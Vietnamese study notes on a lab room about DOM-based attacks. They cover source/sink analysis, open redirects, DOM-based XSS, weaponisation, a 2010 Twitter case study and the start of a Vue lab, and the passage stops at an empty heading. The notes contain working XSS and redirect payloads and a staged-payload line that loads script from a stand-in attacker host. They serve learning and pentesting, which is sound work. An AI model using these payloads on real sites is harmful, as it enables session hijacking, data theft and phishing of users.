# DOM-based Attacks

## Task 2 - The DOM (Document Object Model)

### Bản dịch

Trước khi đi sâu vào các tấn công DOM-based, cần hiểu DOM là gì. **DOM (Document Object Model)** là giao diện lập trình dùng để hiển thị tài liệu web. Khi gửi request đến một ứng dụng web, HTML trong response sẽ được trình duyệt tải lên dưới dạng DOM. Nói cách khác, DOM là **góc nhìn lập trình** của ứng dụng web mà người dùng thấy trong trình duyệt. Sau khi được tải, **JavaScript có thể tương tác với DOM** và cập nhật để thay đổi những gì người dùng nhìn thấy. DOM có **cấu trúc dạng cây**, cho phép developer dùng JavaScript để tìm kiếm hoặc chỉnh sửa các phần tử cụ thể.

Ví dụ thực tế:

```html
<html>
    <head>
        <title>Hello World!</title>
    </head>
    <body>
        <h1> Hello Moon! </h1>
        <p> The earth says hello! </p>
    </body>
</html>
```

Có thể lưu đoạn code trên vào file `index.html` và mở bằng trình duyệt để thử. Phần tử `document` luôn là **gốc (head) của cây**. Cây con `html` chứa toàn bộ mã HTML của trang, được chia thành `head` và `body`. Có thể xem DOM bằng **Developer Tools** của trình duyệt: chuột phải vào trang → chọn **Inspect**.

Với Developer Tools, ta cũng có thể dùng **JavaScript Console** để sửa đổi DOM. Ví dụ tạo một phần tử mới:

1. Bấm vào tab **Console**
2. Tạo một đoạn văn mới:
   ```js
   const paragraph = document.createElement("p");
   ```
3. Tạo một text node mới:
   ```js
   const data = document.createTextNode("Our new text");
   ```
4. Gắn text vào đoạn văn mới:
   ```js
   paragraph.appendChild(data);
   ```
5. Tìm đoạn văn đã có và gắn đoạn văn mới vào:
   ```js
   document.getElementsByTagName("p")[0].appendChild(paragraph);
   ```

Đoạn text mới sẽ xuất hiện trên trang.

Đây cũng chính là **sức mạnh thực sự của tấn công DOM-based**. Nếu có thể inject vào DOM, ta có thể **thay đổi những gì người dùng nhìn thấy**, thậm chí **thực hiện hành động dưới danh nghĩa người dùng** — tức là mạo danh họ! Vấn đề này càng nghiêm trọng hơn với các framework web hiện đại, hay còn gọi là **Single-Page Application (SPA)**, nơi kiểm soát được DOM không chỉ là kiểm soát một trang đơn lẻ mà là **duy trì sự kiểm soát (persistence) trên toàn bộ ứng dụng web**.

---

### Những điều học được

- **DOM là gì:** là biểu diễn dạng cây của trang HTML sau khi trình duyệt tải response. Đây là thứ người dùng thực sự "nhìn thấy", không phải HTML thô từ server.
- **Cấu trúc cây:** `document` → `html` → `head` / `body` → các phần tử con (`title`, `h1`, `p`, ...).
- **JavaScript điều khiển DOM:** JS có thể đọc, tìm kiếm, thêm, sửa, xoá phần tử sau khi trang đã tải → nội dung hiển thị có thể khác hoàn toàn so với HTML gốc.
- **Công cụ thực hành:** DevTools (`Inspect`) để xem DOM; tab `Console` để chạy JS trực tiếp và thao tác DOM.
- **Các API DOM cơ bản:**
  | API | Chức năng |
  |---|---|
  | `document.createElement("p")` | Tạo phần tử mới |
  | `document.createTextNode("...")` | Tạo text node |
  | `element.appendChild(node)` | Gắn node con vào phần tử |
  | `document.getElementsByTagName("p")` | Tìm phần tử theo tên thẻ |
- **Ý nghĩa bảo mật:**
  - Nếu attacker **inject được vào DOM** → có thể thay đổi giao diện (giả mạo nội dung, form đăng nhập giả...) hoặc **thực hiện hành động thay người dùng** (impersonation).
  - Tấn công xảy ra **phía client (trình duyệt)**, nên payload có thể không bao giờ đi qua server → khó phát hiện bằng log/WAF phía server.
  - Với **SPA** (React, Angular, Vue...), toàn bộ ứng dụng chạy trên một DOM duy nhất → kiểm soát DOM = **kiểm soát lâu dài toàn bộ ứng dụng**, không chỉ một trang.

---

## Task 3 - Modern Frontend Frameworks

### Bản dịch

#### Ngày xưa (Back in the Old Days)

Phần lý thuyết cuối cùng trước khi bước vào thế giới tấn công DOM-based là các **frontend framework hiện đại**. Các ứng dụng web truyền thống được xây dựng theo cách mà **response của mỗi request sẽ làm mới toàn bộ DOM**.

Mỗi khi người dùng chuyển sang một phần khác của ứng dụng, response trả về chứa **mã HTML hoàn toàn mới**, và DOM được **dựng lại từ đầu**. Cách này khá cồng kềnh và làm giảm độ phản hồi (responsiveness) của ứng dụng web.

#### Thời hiện đại (The Rise of Modern Times)

Cùng với sự phát triển của các frontend framework hiện đại, một mô hình ứng dụng web mới ra đời: **Single Page Application (SPA)**. SPA chỉ được **tải một lần** khi người dùng truy cập lần đầu, và toàn bộ code được nạp vào DOM. Nhờ JavaScript, thay vì tải lại DOM với mỗi request, **DOM được cập nhật tự động**.

Thay vì tải lại DOM, response **chỉ chứa dữ liệu cần thiết** để cập nhật DOM. Điều này giảm đáng kể overhead của mỗi request; dù lần tải đầu có thể lâu hơn, ứng dụng sẽ phản hồi nhanh hơn nhiều khi sử dụng.

Các framework như **Angular, React, Vue** cho phép developer tạo SPA. Thay vì web server chịu trách nhiệm cả phần DOM, SPA được tải một lần rồi **giao tiếp với web server qua các API request**. Dù tăng độ phản hồi, mô hình này có thể dẫn đến những cấu hình sai và lỗ hổng thú vị. Hai lỗi phổ biến nhất được trình bày dưới đây.

#### Nhầm lẫn ranh giới bảo mật (Confusing of the Security Boundary)

Lỗi phổ biến đầu tiên là **nhầm lẫn vị trí của ranh giới bảo mật**. Trong bảo mật ứng dụng có một câu nói quen thuộc:

> *"Client-side controls are only for the user experience; all security controls must be implemented server-side."*
> (Các cơ chế kiểm soát phía client chỉ phục vụ trải nghiệm người dùng; mọi kiểm soát bảo mật phải được triển khai phía server.)

Điều này quan trọng vì **attacker kiểm soát mọi thứ trong trình duyệt**, nên các kiểm soát phía client đều có thể bị vượt qua.

Không hiểu nguyên tắc này thường dẫn đến **authorisation bypass** (vượt qua phân quyền). Ví dụ: developer vô hiệu hoá nút **"edit"** bằng JavaScript. Nhưng vì bạn có thể sửa DOM trong trình duyệt, bạn có thể **bật lại nút đó** và gửi request → authorisation bypass. Việc vô hiệu hoá nút giúp trải nghiệm người dùng tốt hơn, nhưng **vẫn cần kiểm tra phía server** để đảm bảo người gửi request có quyền thực hiện hành động edit.

#### Kiểm tra dữ liệu đầu vào không đầy đủ (Insufficient User Input Validation)

Lỗi phổ biến thứ hai là **không kiểm tra (validate) dữ liệu đầu vào đầy đủ**. Điều này thường xảy ra khi team frontend và backend **không thống nhất ai chịu trách nhiệm** cho các kiểm soát bảo mật nào.

- Team **frontend** thường cài filter để sanitise/validate input trước khi gửi request đến server. Nhưng như đã nói, attacker có thể bypass kiểm soát frontend. Vì vậy frontend cần đảm bảo **backend cũng thực hiện validate và sanitise** tương tự.
- Ngược lại, team **backend** thường không biết rõ frontend hoạt động thế nào, nên dễ **gửi dữ liệu thô, chưa sanitise, chưa lọc** về frontend trong response, với kỳ vọng frontend sẽ sanitise trước khi hiển thị.

Kết quả thường là **không team nào chịu trách nhiệm** validate input. Mỗi team nghĩ team kia lo bảo mật → tạo ra lỗ hổng, cho phép các tấn công như **Cross-Site Scripting (XSS)** hoặc **Cross-Site Request Forgery (CSRF)**.

Vấn đề càng nghiêm trọng trong thời hiện đại, khi hầu hết ứng dụng không còn hoạt động độc lập mà **tích hợp chặt chẽ với các ứng dụng/hệ thống khác**. Dữ liệu chưa sanitise được inject vào **Ứng dụng A** có thể vô hại với A, nhưng developer của **Ứng dụng B** có thể lầm tưởng dữ liệu này đã được sanitise → dẫn đến lỗ hổng ở B thông qua dữ liệu đến từ A.

---

### Những điều học được

- **Ứng dụng web truyền thống vs SPA:**
  | | Truyền thống | SPA |
  |---|---|---|
  | Mỗi request | Server trả về HTML mới hoàn toàn | Server trả về dữ liệu (thường JSON qua API) |
  | DOM | Dựng lại từ đầu mỗi lần | Tải 1 lần, JS cập nhật từng phần |
  | Ai quản lý DOM | Server | Trình duyệt (JS framework) |
  | Tốc độ | Chậm khi điều hướng | Tải đầu lâu, sau đó rất nhanh |
- **Framework SPA phổ biến:** Angular, React, Vue → frontend nói chuyện với backend qua **API**.
- **Nguyên tắc vàng:** *Kiểm soát phía client chỉ để phục vụ UX, mọi kiểm soát bảo mật phải nằm ở server.* Attacker có toàn quyền với mọi thứ trong trình duyệt (DOM, JS, request).
- **Lỗi 1 – Nhầm ranh giới bảo mật → Authorisation bypass:**
  - Ví dụ: nút "edit" bị disable bằng JS → dùng DevTools xoá thuộc tính `disabled` hoặc gửi thẳng request API → vượt phân quyền.
  - **Khi pentest:** đừng tin vào UI. Tìm các nút/chức năng bị ẩn hoặc disable, đọc JS để tìm endpoint API, rồi gọi trực tiếp bằng Burp/curl xem server có kiểm tra quyền không.
- **Lỗi 2 – Validate input không đầy đủ → XSS, CSRF:**
  - Frontend lọc input → bị bypass bằng cách gửi request trực tiếp.
  - Backend trả dữ liệu thô → trông chờ frontend sanitise khi hiển thị.
  - ⇒ **"Ai cũng nghĩ người kia lo"** → không ai lo cả.
  - **Khi pentest:** gửi payload thẳng tới API (bỏ qua filter frontend), rồi kiểm tra xem dữ liệu đó được hiển thị lại ở đâu và có được encode/sanitise không.
- **Rủi ro từ tích hợp hệ thống:** dữ liệu vô hại với ứng dụng A có thể trở thành payload nguy hiểm khi ứng dụng B tin tưởng và hiển thị nó → luôn coi dữ liệu từ hệ thống khác là **untrusted**.

---

## Task 4 - DOM-based Attacks

### Bản dịch

Sau khi đã có đủ kiến thức nền, cuối cùng chúng ta có thể xem xét **tấn công DOM-based**. Ở task trước có nói rằng các kiểm soát bảo mật phía client chỉ phục vụ trải nghiệm người dùng. Tuy nhiên, với sự phát triển của các ứng dụng dùng frontend framework hiện đại, **quy tắc này không còn hoàn toàn đúng nữa**. Chính việc **bỏ qua kiểm soát bảo mật phía client** là nguyên nhân dẫn đến tấn công DOM-based.

#### Server-side "mù" (The Blind Server-Side)

Có nhiều loại tấn công DOM-based khác nhau, nhưng tất cả có thể tóm gọn lại là: **không validate và sanitise đầy đủ input của người dùng trước khi dùng nó trong JavaScript để thay đổi DOM**. Trong ứng dụng web hiện đại, developer viết các hàm thay đổi DOM **mà không gửi request mới nào đến web server hay API**. Ví dụ:

- Người dùng bấm vào một tab trên thanh điều hướng. Vì dữ liệu của tab đã được tải sẵn qua API, người dùng được chuyển sang tab mới bằng cách **sửa DOM** để đặt tab nào được hiển thị.
- Người dùng lọc kết quả trong một bảng. Vì toàn bộ kết quả đã được tải, JavaScript sẽ **thu gọn tập dữ liệu hiện có** rồi nạp lại vào DOM để hiển thị.

Trong các ví dụ này và nhiều hành động khác, **không có request nào gửi đến API**, vì không cần làm mới dữ liệu. Nhưng điều này dẫn đến một vấn đề thú vị: nếu mọi kiểm soát validate/sanitise dữ liệu đều nằm ở server, thì **lúc này cái gì bảo vệ chúng ta?** Vì vậy, với ứng dụng web hiện đại, **kiểm soát bảo mật phía client đã trở nên quan trọng hơn rất nhiều**.

#### Source và Sink

Như đã nói, mọi tấn công DOM-based đều bắt đầu từ việc **input không đáng tin của người dùng đi vào đoạn JavaScript sửa DOM**. Để dễ phát hiện, ta gọi chúng là **source** và **sink**:

- **Source:** vị trí mà dữ liệu không đáng tin từ người dùng được đưa vào một hàm JavaScript.
- **Sink:** vị trí mà dữ liệu đó được JavaScript dùng để cập nhật DOM.

Nếu **không có sanitise hoặc validate** dữ liệu giữa source và sink → có thể dẫn đến tấn công DOM-based. Áp dụng cho hai ví dụ trên:

| Ví dụ | Source | Sink |
|---|---|---|
| Người dùng bấm tab trên thanh điều hướng | Khi bấm tab mới, developer có thể cập nhật URL với `#tabname2` để chỉ ra tab đang active. | Một hàm JS chạy khi URL thay đổi, lấy thông tin tab mới và hiển thị đúng tab. |
| Người dùng lọc kết quả trong bảng | Input người dùng nhập vào textbox được dùng để lọc kết quả. | Một hàm JS chạy khi nội dung textbox thay đổi và dùng nó để lọc tập dữ liệu. |

Ví dụ đầu tiên khá thú vị. Dù input ban đầu chỉ là **một cú click chuột**, developer lại chuyển nó thành **một thay đổi trên URL**. Dùng ký tự `#` trong URL là cách làm phổ biến, gọi là **fragment**.

Bạn đã bao giờ đọc một bài blog, gửi URL cho bạn bè, và khi họ mở link thì trang mở đúng ngay đoạn bạn đang đọc chưa? Đó là do JavaScript **cập nhật phần `#` của URL** khi bạn đọc, để chỉ ra heading gần nhất với vị trí hiện tại. Khi bạn gửi URL, thông tin này cũng được gửi theo; khi trang tải, JavaScript lấy lại thông tin đó và tự cuộn đến vị trí của bạn. Trong ví dụ của ta, nếu gửi link cho người khác, họ sẽ thấy đúng tab bạn đang xem lúc tạo link. Điều này rất tốt cho trải nghiệm người dùng, nhưng **nếu không validate dữ liệu được chèn vào URL** thì có thể dẫn đến tấn công DOM-based.

#### DOM-based Open Redirection

Giả sử developer frontend dùng giá trị sau `#` để xác định **vị trí điều hướng** của ứng dụng. Điều này có thể dẫn đến **DOM-based open redirect**. Ví dụ code JavaScript:

```js
goto = location.hash.slice(1)
if (goto.startsWith('https:')) {
  location = goto;
}
```

- **Source:** `location.hash.slice(1)` — lấy phần sau dấu `#` trong URL.
- **Sink:** `location` — giá trị được gán trực tiếp vào location của DOM mà không sanitise.

Ta có thể tạo URL sau để khai thác:

```
https://realwebsite.com/#https://attacker.com
```

Khi DOM tải xong, JavaScript sẽ lấy giá trị sau `#` là `https://attacker.com` và **redirect nạn nhân đến website độc hại** của ta. Đây là một ví dụ khá "hiền". Còn nhiều ví dụ khác, nhưng loại chúng ta quan tâm nhất là **DOM-based XSS**.

Còn nhiều loại tấn công DOM-based khác, nhưng **nguyên lý chung đều giống nhau**: input người dùng được dùng trực tiếp trong JavaScript mà không sanitise hoặc validate, cho phép attacker **kiểm soát một phần của DOM**.

---

### Những điều học được

- **Nguyên tắc "chỉ server mới cần bảo mật" không còn đủ:** trong SPA, nhiều thao tác (chuyển tab, lọc bảng, tìm kiếm...) xử lý hoàn toàn bằng JS trên trình duyệt, **không có request nào tới server** → server không thể kiểm tra được → **cần cả kiểm soát bảo mật phía client**.
  - Task 3: kiểm soát client **không thay thế** được kiểm soát server (chống authorisation bypass).
  - Task 4: kiểm soát server **cũng không thay thế** được kiểm soát client (chống DOM-based attack).
  - ⇒ Cần **cả hai**.
- **Bản chất của DOM-based attack:** input không đáng tin → đi vào JavaScript → JS dùng nó để sửa DOM, **không qua sanitise/validate**.
- **Mô hình Source → Sink:**
  - **Source** = nơi dữ liệu do attacker kiểm soát đi vào JS. Ví dụ: `location.hash`, `location.search`, `location.href`, `document.URL`, `document.referrer`, `window.name`, `postMessage`, giá trị trong input/textbox, `localStorage`.
  - **Sink** = nơi dữ liệu được dùng để thay đổi DOM hoặc thực thi. Ví dụ: `location` / `location.href` (redirect), `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout()` với chuỗi, `element.src`.
  - Lỗ hổng xuất hiện khi **có đường đi từ source đến sink mà không có sanitise/validate ở giữa**.
- **URL fragment (`#`):**
  - Dùng để lưu trạng thái giao diện (tab đang mở, vị trí đọc...) → tiện chia sẻ link.
  - **Phần sau `#` không được gửi lên server** trong HTTP request → server hoàn toàn "mù" với payload, log/WAF phía server không thấy → đây là source rất hay bị lợi dụng.
- **DOM-based Open Redirect:**
  - Code lỗi: `location = location.hash.slice(1)` (chỉ check `startsWith('https:')`, không check domain).
  - Payload: `https://realwebsite.com/#https://attacker.com`.
  - Tác động: lợi dụng domain thật để lừa nạn nhân (phishing), vì link trông như của trang hợp pháp.
  - **Cách sửa:** dùng allowlist domain/đường dẫn hợp lệ, hoặc chỉ cho phép đường dẫn tương đối nội bộ.
- **Mục tiêu quan trọng nhất:** **DOM-based XSS** (sẽ học ở các task tiếp theo).
- **Khi pentest:** đọc file JS của ứng dụng, tìm các **source** (`location.hash`, `location.search`...) và lần theo xem chúng có chảy vào **sink** nguy hiểm nào không (DevTools → Sources, hoặc Burp DOM Invader).

---

## Task 5 - DOM-based XSS

### Bản dịch

**DOM-based XSS** là một nhánh của tấn công DOM-based. Tuy nhiên, đây là dạng **nguy hiểm nhất**, vì nó cho phép bạn **inject mã JavaScript và chiếm toàn quyền điều khiển trình duyệt**. Giống mọi tấn công DOM-based, ta cần một **source** và một **sink** để thực hiện.

**Source phổ biến nhất** cho DOM-based XSS là **URL**, cụ thể hơn là **URL fragment**, được truy cập qua source `window.location`. Lý do là ta có thể **tạo một link chứa fragment độc hại rồi gửi cho người dùng**. Trong hầu hết trường hợp, fragment không được web server xử lý mà được phản chiếu (reflect) lại trong response, dẫn đến DOM-based XSS. Tuy nhiên, cần lưu ý rằng **hầu hết trình duyệt hiện đại sẽ URL-encode dữ liệu**, điều này có thể ngăn tấn công. Vì vậy, các tấn công dùng URL làm source đã **giảm đi đáng kể**. Hãy xem một ví dụ dùng fragment trong URL làm source.

#### DOM-based XSS qua jQuery

Tiếp tục ví dụ về vị trí trang, xét đoạn jQuery sau dùng để điều hướng trang đến vị trí xem gần nhất:

```js
$(window).on('hashchange', function() {
	var element = $(location.hash);
	element[0].scrollIntoView();
});
```

Vì giá trị hash là **source** mà ta kiểm soát được, ta có thể inject payload XSS vào **sink** là selector `$()` của jQuery. Ví dụ, nếu ta đặt URL như sau:

```
https://realwebsite.com#<img src=1 onerror=alert(1)></img>
```

Tuy nhiên, cách này **chỉ XSS được chính mình** (self-XSS). Để XSS người dùng khác, ta cần cách **tự động kích hoạt hàm `hashchange`**. Cách đơn giản nhất là dùng **iFrame** để đưa payload:

```html
<iframe src="https://realwebsite.com#" onload="this.src+='<img src=1 onerror=alert(1)>'"></iframe>
```

> *Ghi chú: đoạn iframe trong bài gốc bị thiếu dấu `"` và `>` đóng; bản trên đã được sửa cho đúng cú pháp.*

Khi website tải xong, giá trị `src` được cập nhật để chứa payload XSS → **kích hoạt hàm `hashchange`** → payload XSS chạy.

Đây là một ví dụ về cách thực hiện XSS. Tuy nhiên, còn nhiều sink khác có thể dùng, gồm **sink JavaScript thông thường** và **sink riêng của framework** như jQuery, Angular. Danh sách đầy đủ các sink có thể tham khảo tại trang của PortSwigger (DOM-based XSS). Như đã thấy, phần khó nằm ở việc **weaponise (vũ khí hoá)** DOM-based XSS. Nếu không weaponise được, ta chỉ đang XSS chính mình — **không có giá trị gì**. Đây là vấn đề cốt lõi của DOM-based XSS. May mắn là việc weaponise có thể thực hiện **qua các kênh XSS thông thường**!

#### DOM-Based XSS vs XSS thông thường

Khi tìm XSS, có thể trông như stored hoặc reflected XSS bình thường, nhưng trong một số trường hợp, thực chất đó lại là **stored hoặc reflected DOM-based XSS**. Điểm khác biệt chính là **sink nằm ở đâu**:

- Nếu dữ liệu không đáng tin **đã được inject vào sink ở phía server** và **response chứa sẵn payload** → **XSS thông thường**.
- Nếu **DOM đã tải xong hoàn toàn**, sau đó mới nhận dữ liệu không đáng tin và **được nạp vào qua JavaScript** → **DOM-based XSS**.

Dù cách khai thác có thể không khác nhau, nhưng **cách khắc phục thì khác**:
- Với XSS thông thường: dùng **HTML entity encoding phía server**.
- Với DOM-based XSS: cần **điều tra sâu hàm JavaScript cụ thể** đã nạp dữ liệu. Trong đa số trường hợp, nên **dùng một hàm khác** (an toàn hơn).

---

### Những điều học được

- **DOM-based XSS** = dạng DOM-based attack nguy hiểm nhất → chạy được JS tuỳ ý trong trình duyệt nạn nhân (đánh cắp cookie/token, thực hiện hành động thay nạn nhân, sửa giao diện...).
- **Source phổ biến nhất:** URL, đặc biệt là fragment (`window.location`, `location.hash`) vì attacker dễ gửi link độc hại cho nạn nhân.
  - Hạn chế: trình duyệt hiện đại **URL-encode** các ký tự như `<`, `>`, `"` → nhiều payload qua URL không còn hoạt động.
- **Ví dụ jQuery:**
  - Source: `location.hash`.
  - Sink: `$()` — nếu chuỗi truyền vào trông giống HTML, jQuery sẽ **tạo phần tử HTML** thay vì tìm selector → `<img src=1 onerror=alert(1)>` được tạo ra và `onerror` chạy JS.
  - *Lưu ý thêm:* từ **jQuery 1.9** trở đi, `$()` chỉ coi chuỗi là HTML nếu nó **bắt đầu bằng `<`**; vì `location.hash` luôn bắt đầu bằng `#` nên lỗi này chủ yếu xảy ra ở **jQuery phiên bản cũ** → khi pentest nên kiểm tra version jQuery.
- **Self-XSS vs XSS có giá trị:**
  - Payload chỉ chạy trên trình duyệt của mình → vô giá trị.
  - Cần **weaponise** để kích hoạt trên trình duyệt nạn nhân, ví dụ:
    - Dùng `<iframe>` trên trang của attacker, sau khi tải xong thì sửa `src` để thêm payload vào hash → kích hoạt sự kiện `hashchange`.
    - Kết hợp với stored/reflected XSS thông thường.
  - Lưu ý: kỹ thuật iframe chỉ hoạt động nếu trang đích **cho phép bị nhúng iframe** (không có `X-Frame-Options` hoặc CSP `frame-ancestors` chặn).
- **Các loại sink:**
  - Sink JS gốc: `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout()`/`setInterval()` với chuỗi, `element.src`...
  - Sink jQuery: `$()`, `.html()`, `.append()`, `.after()`, `.attr()`...
  - Sink Angular: biểu thức template (`{{ }}`) ở AngularJS cũ, `bypassSecurityTrust...()`.
  - Tham khảo đầy đủ: PortSwigger Web Security Academy → *DOM-based XSS*.
- **Phân biệt DOM-based XSS và XSS thông thường:**
  | | XSS thông thường (Reflected/Stored) | DOM-based XSS |
  |---|---|---|
  | Sink nằm ở | Server (payload được chèn vào HTML response) | Client (JS chèn payload vào DOM sau khi tải) |
  | Payload có trong response HTML? | Có | Không nhất thiết (đặc biệt nếu nằm ở fragment `#`) |
  | Cách khắc phục | **HTML entity encoding phía server** | Tìm hàm JS gây lỗi và **thay bằng hàm an toàn** (vd: `innerHTML` → `textContent`, `.html()` → `.text()`) |
- **Mẹo phân biệt khi pentest:** xem **View Page Source** (HTML gốc từ server) với **Inspect/DOM** (sau khi JS chạy). Nếu payload chỉ xuất hiện trong DOM mà không có trong source → **DOM-based XSS**.

---

## Task 6 - Weaponising DOM-based XSS

### Bản dịch

Để **weaponise (vũ khí hoá)** DOM-based XSS, ta phải dựa vào **hai cách đưa payload XSS truyền thống**: **lưu trữ (stored)** và **phản chiếu (reflected)**. Đây là lý do DOM-based XSS, và các tấn công DOM-based nói chung, **rất khó khai thác**. Không có phương thức đưa payload phù hợp, bạn chỉ đang tấn công chính mình chứ không phải mục tiêu.

Để giải quyết, ta cần web server **lưu payload của ta để gửi sau**, hoặc **gửi payload qua cơ chế phản chiếu**. Lúc này, DOM-based XSS của ta trở thành một cuộc tấn công **Stored hoặc Reflected XSS**. Room này yêu cầu bạn đã nắm kiến thức cơ bản về XSS và các dạng của nó.

Như đã nói ở task trước, reflected XSS — đặc biệt khi source là URL — trở nên khó khăn vì trình duyệt hiện đại **URL-encode** dữ liệu. Điều này thường khiến ta chỉ còn **stored XSS** làm cơ chế đưa payload. Tuy nhiên, nó cũng **mở ra nhiều source mới**. Nếu thực hiện XSS qua dữ liệu người dùng được lưu trữ, ta cần tìm **sink nơi dữ liệu này được chèn vào mà không sanitise hoặc validate**.

#### Hướng dẫn chung về weaponise

Trước khi xem case study, hãy nói về việc weaponise XSS nói chung. Thường bạn sẽ thấy việc làm payload `alert('XSS')` chạy được là **dễ**. Nhưng thường đó cũng là lúc niềm vui kết thúc, và nói thật thì ta **chưa thực sự chứng minh được tác động (impact)**.

"Cái nạng" tiếp theo hay được dùng là **đánh cắp cookie** của người dùng. Tuy nhiên, việc này nhanh chóng gặp vấn đề khi cookie được bảo vệ bằng cờ **`HttpOnly`**, không cho JavaScript đọc giá trị cookie. Ta cần đi sâu hơn để weaponise lỗ hổng XSS, đạt được một exploit thực sự và **chứng minh tác động thật** của phát hiện.

Để weaponise XSS hoàn toàn, trước hết ta cần nhận ra **sức mạnh của những gì mình đang có**. Khi đã thực thi XSS hoàn toàn và tải được một **staged payload**, ta **kiểm soát được trình duyệt của người dùng**. Nghĩa là ta có thể **tương tác với ứng dụng web như chính người dùng**. Ta không cần pop alert hay đánh cắp cookie. Ta có thể **ra lệnh cho trình duyệt gửi request thay mặt người dùng**. Đây là điều khiến XSS mạnh đến vậy. Ngay cả khi tìm thấy XSS trên một trang không có gì nhạy cảm, ta vẫn có thể ra lệnh cho trình duyệt **lấy thông tin từ các trang khác nhạy cảm hơn** hoặc **thực hiện các hành động làm thay đổi trạng thái (state-changing)** thay mặt người dùng. Tất cả những gì cần làm là **hiểu chức năng của ứng dụng** và **tuỳ chỉnh payload XSS** để tận dụng chức năng đó. Hãy xem một case study.

#### Case study DOM-Based XSS

Năm **2010**, người ta phát hiện **Twitter (nay là X)** có lỗ hổng DOM-based XSS. Trong một bản cập nhật JavaScript, Twitter đã thêm hàm sau:

```js
//<![CDATA[
(function(g){var a=location.href.split("#!")[1];if(a){g.location=g.HBR=a;}})(window);
//]]>
```

Hàm này tìm `#!` trong URL và **gán phần nội dung phía sau vào `window.location`**, tạo ra cả **source** (`location.href`) lẫn **sink** (`window.location`) mà **không validate/sanitise** dữ liệu. Vì vậy, attacker có thể lấy được pop-up chỉ với payload:

```
http://twitter.com/#!javascript:alert(document.domain);
```

Như đã nói, payload này bản thân chẳng làm được gì nhiều. Tuy nhiên, lỗ hổng đã bị các threat actor weaponise. Lỗ hổng được weaponise bằng hàm JavaScript **`onmouseover`** để tạo ra một **worm** có khả năng:

- **Tự retweet** để lan sang người dùng mới.
- **Chuyển hướng người dùng** sang các website khác, một số chứa payload độc hại tiếp theo.
- **Hiển thị pop-up** và các hành vi gây phiền khác, có thể dùng để **phishing thông tin cá nhân**.

Cuối cùng, exploit đã được weaponise này ảnh hưởng đến **hàng nghìn người dùng**. Cần nhớ rằng đây là năm 2010. Nếu một lỗi như vậy được tìm thấy ngày nay, tác động sẽ còn lớn hơn nhiều.

---

### Những điều học được

- **Vấn đề cốt lõi của DOM-based XSS là delivery (cách đưa payload đến nạn nhân):** không có delivery = self-XSS = vô giá trị.
- **Hai kênh delivery:**
  | Kênh | Cách hoạt động | Hạn chế |
  |---|---|---|
  | **Reflected** | Gửi link chứa payload (thường qua URL/fragment) cho nạn nhân | Trình duyệt hiện đại URL-encode → payload hay bị vô hiệu |
  | **Stored** | Lưu payload vào server (comment, profile, tên, tin nhắn...) → nạn nhân tải dữ liệu → JS chèn vào sink | Phải tìm được sink không sanitise dữ liệu lấy từ API |
  - ⇒ Trên thực tế, **stored** thường là kênh khả thi nhất. Mọi dữ liệu do người dùng lưu (lấy qua API, JSON) đều là **source tiềm năng**.
- **`alert()` không phải là impact:** chỉ chứng minh JS chạy được, chưa chứng minh mức độ nguy hiểm.
- **Đánh cắp cookie không phải lúc nào cũng được:** cờ `HttpOnly` chặn `document.cookie`.
- **Sức mạnh thật của XSS = điều khiển trình duyệt của nạn nhân:**
  - Gửi request **thay mặt nạn nhân** (cookie tự động đính kèm, kể cả cookie `HttpOnly`).
  - **Đọc dữ liệu** từ các trang nhạy cảm khác **cùng origin** (vd: `fetch('/account')` rồi gửi kết quả về server attacker).
  - Thực hiện **hành động thay đổi trạng thái**: đổi email/mật khẩu, tạo admin, chuyển tiền, đăng bài...
  - Đọc **token** trong `localStorage`/`sessionStorage` (SPA hay lưu JWT ở đây, không có `HttpOnly` bảo vệ).
  - Bypass được **CSRF token**, vì JS cùng origin có thể đọc token trong trang rồi gửi kèm request.
  - ⇒ XSS ở một trang "không quan trọng" vẫn có thể ảnh hưởng **toàn bộ ứng dụng**.
- **Quy trình weaponise:** tìm XSS → nạp **staged payload** (vd: `<script src="https://attacker/x.js">`) → **hiểu chức năng của ứng dụng** → viết payload tận dụng chức năng đó để chứng minh impact.
- **Case study Twitter 2010:**
  - Source: `location.href.split("#!")[1]`.
  - Sink: `window.location` → gán chuỗi `javascript:...` sẽ **thực thi JS**.
  - Payload: `http://twitter.com/#!javascript:alert(document.domain);`
  - Weaponise thành **worm** (tự retweet, redirect, phishing) → ảnh hưởng hàng nghìn người dùng.
  - Bài học: **sink `location` không chỉ gây open redirect** (Task 4) mà còn gây **XSS** qua scheme `javascript:` → khi validate URL phải dùng **allowlist scheme** (`http:`/`https:`) và domain.
  - *Ghi chú thêm:* theo nhiều nguồn, worm `onmouseover` (09/2010) thực chất khai thác một lỗi **stored XSS** khác trong cách Twitter hiển thị link trong tweet, còn lỗi `#!` là một lỗi DOM-based XSS riêng được công bố cùng thời điểm. Bài học vẫn giữ nguyên: XSS khi được weaponise + có cơ chế tự lan truyền → tác động rất lớn.


## Task 7 - Thực hành: Tìm & khai thác DOM-based XSS (case study Bdays)

### 1. Trinh sát: tìm file chứa lỗ hổng

Đây là một **SPA Vue build bằng Vite**, nên toàn bộ source frontend được tải về trình duyệt — ta lục thẳng ở đó.

**a. Liệt kê source.** Mở DevTools → tab **Sources**. Vite dev server phơi bày `src/components/*.vue`: thấy `Bdays.vue`, `Alert.vue`, `Ping.vue`, `App.vue` và router. Muốn lấy **nguyên văn source** (không phải bản đã biên dịch), fetch kèm `?raw`:

```js
fetch('/src/components/Bdays.vue?raw').then(r => r.text()).then(console.log)
```

**b. Săn "sink" nguy hiểm bằng cách tìm từ khoá.** Thay vì đọc từng dòng, trong Sources dùng **tìm kiếm toàn cục** (`Ctrl+Shift+F`) cho các mẫu hay gây lỗi: `v-html`, `innerHTML`, `eval`, `document.write`, `localStorage`. Gõ `v-html` → trúng đúng **một chỗ** trong `Bdays.vue` (DevTools báo "1 of 1"). Đó là manh mối dẫn thẳng tới file.

**c. Đối chiếu bản biên dịch và bản nguồn.** Hai bản của cùng một component: bản Vite đã biên dịch và bản source gốc (`?raw`), khớp nhau qua **source map** (chuỗi `sourceMappingURL` base64 ở cuối file). Điểm nghi vấn nằm ở **dòng 26** của bản nguồn:

```html
<td><p v-html=bday.person></p></td>
```

Trong bản biên dịch nó tương ứng:

```js
_createElementVNode("p", { innerHTML: bday.person })
```

### 2. Phân tích sink & luồng dữ liệu

